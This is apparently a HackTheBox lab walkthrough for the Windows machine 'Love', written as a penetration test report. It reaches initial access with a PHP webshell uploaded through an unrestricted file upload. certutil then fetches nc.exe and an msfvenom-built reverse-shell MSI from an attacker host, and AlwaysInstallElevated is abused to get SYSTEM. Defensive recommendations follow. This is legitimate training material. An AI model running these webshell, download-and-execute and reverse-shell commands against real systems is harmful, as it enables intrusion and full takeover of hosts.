HTB - LOVE | Penetration Test Report & Walkthrough

Machine: LOVE (HackTheBox)
IP: 10.10.10.239
OS: Windows
Difficulty: Easy
Date: 27.11.2025
Author: Marcotech Cyber Solutions LTD

---

 Table of Contents
1. [Reconnaissance](#reconnaissance)
2. [Enumeration](#enumeration)
3. [Initial Access](#initial-access)
4. [Shell Access](#shell-access)
5. [Privilege Escalation](#privilege-escalation)
6. [Flags](#flags)
7. [Findings Summary](#findings-summary)
8. [Recommendations](#recommendations)

---

 Reconnaissance

Nmap scan:
```bash
nmap 10.10.10.239
```

Open ports found:

| Port | Service |
|------|---------|
| 80 | HTTP |
| 135 | MSRPC |
| 139 | NetBIOS |
| 443 | HTTPS |
| 445 | Microsoft-DS |
| 3306 | MySQL |
| 5000 | UPnP |
| 5985 | WSMAN |
| 5986 | WSMANS |

---

 Enumeration

Gobuster scan:
```bash
gobuster dir -u http://10.10.10.239 -w /usr/share/wordlists/dirb/common.txt -x php,txt,html -t 50
```

Key paths discovered:

| Path | Status | Notes |
|------|--------|-------|
| /admin | 301 | Voting System login panel |
| /images | 301 | Browsable file directory |
| /includes | 301 | Included files |
| /plugins | 301 | Plugin directory |

- `/admin` - exposed a Voting System login page (username + password)
- `/images` - open directory listing with accessible files (images, text)

---

 Initial Access

Vulnerability: Unrestricted File Upload in `/admin/candidates_add.php`

Reference: https://sploitus.com/exploit?id=344BA265-411D-5A0B-A3CA-A29BF63963F3

Steps:
1. Intercepted a GET request to `/admin/candidates_add.php` using BurpSuite
2. Converted it to a POST request with a malicious PHP webshell as the uploaded file:

```
Content-Disposition: form-data; name="photo"; filename="shell.php"
Content-Type: application/octet-stream

<?php echo exec($_GET["cmd"]); ?>
```

3. File was uploaded to `/images/` directory
4. Confirmed execution by browsing to:
```
http://10.10.10.239/images/shell.php
```
Output: `love\phoebe` - confirming RCE as user -"phoebe"

---

 Shell Access

Step 1 - Download nc.exe to the target using certutil:
```bash
certutil.exe -urlcache -split -f http://10.10.14.43/nc.exe nc.exe
```
(Hosted via `sudo python3 -m http.server 80` on attacker machine)

Step 2 - Open listener:
```bash
nc -lvnp 4444
```

Step 3 - Trigger reverse shell via browser:
```
http://10.10.10.239/images/shell2.php?cmd=nc.exe 10.10.14.43 4444 -e cmd.exe
```

 Reverse shell received as `love\phoebe`

---

 Privilege Escalation

Method: Malicious MSI via Windows Installer Service (AlwaysInstallElevated)

Step 1 - Generate payload:
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.43 LPORT=5555 -f msi -o privesc.msi
```

Step 2 - Deliver to target:
```bash
certutil.exe -urlcache -split -f http://10.10.14.43/privesc.msi privesc.msi
```

Step 3 - Open listener:
```bash
nc -lvnp 5555
```

Step 4 - Execute on target:
```
msiexec /quiet /qn /i C:\xampp\htdocs\omrs\images\privesc.msi
```

 Shell received as `nt authority\system`



 Flags

| Flag | Value | Path |
|------|-------|------|
| user.txt | `83968c58b3d2adfaca83e4**********` | `C:\Users\Phoebe\Desktop\user.txt` |
| root.txt | `0741a2b2864fee2ed9418a**********` | `C:\Users\Administrator\Desktop\root.txt` |



 Findings Summary

| ID | Title | Severity |
|----|-------|----------|
| M-01 | Directory Enumeration | 🟡 Medium |
| M-02 | Unrestricted File Upload | 🔴 Critical |
| M-03 | Remote Code Execution (Webshell) | 🔴 Critical |
| M-04 | certutil Arbitrary File Download | 🟠 High |
| M-05 | Reverse Shell via nc.exe | 🟠 High |
| M-06 | Privilege Escalation via MSI | 🔴 Critical |
| M-07 | Weak Admin Panel Authentication | 🟡 Medium |
| M-08 | Sensitive Data Exposure in /images | 🟢 Low |


 Recommendations

- Block directory listing on Apache - disable `Options Indexes` in config
- Restrict file uploads - whitelist image MIME types only, block `.php`, `.phtml`, `.asp`; store uploads outside webroot
- Disable script execution in the uploads/images folder
- Block certutil.exe for internet downloads via AppLocker or WDAC policy
- Block nc.exe and similar tools - enforce execution permissions
- Harden Windows Installer - disable AlwaysInstallElevated, restrict MSI installs
- Protect the admin panel - add CAPTCHA, rate limiting, and MFA
- Audit /images folder - remove sensitive files and enforce access controls.

---

*Report by Marcotech Cyber Solutions LTD | Confidential & Proprietary*
